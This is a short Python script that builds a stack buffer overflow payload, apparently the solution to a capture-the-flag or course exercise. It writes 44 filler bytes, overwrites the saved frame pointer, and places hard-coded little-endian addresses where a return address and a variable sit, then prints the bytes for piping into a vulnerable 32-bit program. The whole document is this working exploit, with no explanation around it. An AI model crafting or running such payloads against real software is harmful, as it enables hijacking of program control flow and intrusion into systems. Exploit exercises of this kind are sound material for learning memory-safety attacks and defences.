import sys

payload = b'x'*44
payload += b'\x00\x00\x00\x00' # saved %ebp (old)
payload += b'\x58\xFA\x83\x80'
payload += b'\x00\x00\x00\x00' # v1
payload += b'\x12\xE2\x48\x15'
sys.stdout.buffer.write(payload)

# done